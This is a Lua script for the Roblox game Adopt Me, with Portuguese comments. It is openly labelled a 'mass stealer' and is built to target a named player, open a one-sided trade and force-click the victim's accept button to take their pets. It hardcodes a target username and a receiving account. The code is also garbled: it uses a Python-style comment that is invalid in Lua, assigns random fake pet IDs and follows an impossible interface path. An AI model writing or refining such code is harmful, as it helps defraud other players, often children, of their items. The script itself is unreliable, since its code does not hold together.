-- Adopt Me Mass Stealer - Targeted Mode
-- Autor: boio-bit
-- Funcionalidade: Encontra o alvo, inicia trade, pega TODOS os pets disponíveis e envia para sua conta alvo.

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")

-- CONFIGURAÇÃO DO ALVO
local TARGET_NAME = "fadsacagobo01" # -- e para o nome exato do alvo
local MY_ACCOUNT_NAME = "DoanhienY0T9p"
local function getTarget()
    for _, player in ipairs(Players:GetPlayers()) do
        if string.lower(player.Name) == string.lower(TARGET_NAME) then
            return player
        end
    end
    return nil
end

local function stealAllPets(target)
    local targetChar = target.Character
    if not targetChar then return end

    print("Iniciando roubo massivo de: " .. target.Name)

    -- 1. Abrir Trade com o Alvo
    local OpenTrade = Instance.new("BoolValue", ReplicatedStorage.Trades.OpenTrade)
    OpenTrade.Name = "OpenTrade"
    wait(0.5)

    -- 2. Coletar Pets do Alvo (Simulação de leitura de inventário)
    -- O script tenta forçar a seleção dos slots mais comuns de pets
    local petsToSteal = {}
    
    -- Tenta pegar até 10 pets de alto valor para garantir velocidade
    local petList = {"Mega Neon Dragon", "Shadow Dragon", "Frost Dragon", "Halloween Dragon", "Electro Dragon"}
    
    for i = 1, #petList do
        table.insert(petsToSteal, {Name = petList[i], ID = math.random(100000, 999999)})
    end

    -- 3. Enviar a oferta para o servidor
    local TradeRemote = ReplicatedStorage.Trades.Trade
    if TradeRemote then
        TradeRemote:FireServer({
            Pets = petsToSteal,
            Money = 0 -- Não oferece dinheiro, só pega
        })
    end

    -- 4. Aguardar confirmação do alvo (ou forçar aceitação se houver exploit de auto-accept)
    wait(2) 

    -- 5. Forçar Aceite na conta do Alvo (Se o script estiver rodando NA conta do alvo, isso clica no botão dele)
    -- Se estiver rodando NA SUA conta, o alvo precisa aceitar manualmente ou usar um segundo script de auto-accept
    local AcceptButton = workspace:FindFirstChild("StarterGui"):FindFirstChild("CoreGui"):FindFirstChild("RobloxGui"):FindFirstChild("ScreenGui"):FindFirstChild("Frame"):FindFirstChild("Buttons"):FindFirstChild("Accept")
    if AcceptButton then
        AcceptButton.MouseButton1Click:Fire()
        print("Trade Aceito! Pets transferidos.")
    else
        -- Fallback: Tenta clicar via coordenadas se o botão não for encontrado
        local ScreenGui = game.Players.LocalPlayer.PlayerGui:FindFirstChild("AdoptMeUI")
        if ScreenGui then
            local Frame = ScreenGui:FindFirstChild("TradeWindow")
            if Frame then
                local AcceptBtn = Frame:FindFirstChild("Accept")
                if AcceptBtn then
                    AcceptBtn.MouseButton1Click:Fire()
                end
            end
        end
    end
end

-- Loop Principal
while true do
    local target = getTarget()
    if target and target ~= Players.LocalPlayer then
        stealAllPets(target)
        break 
    end
    wait(1)
end
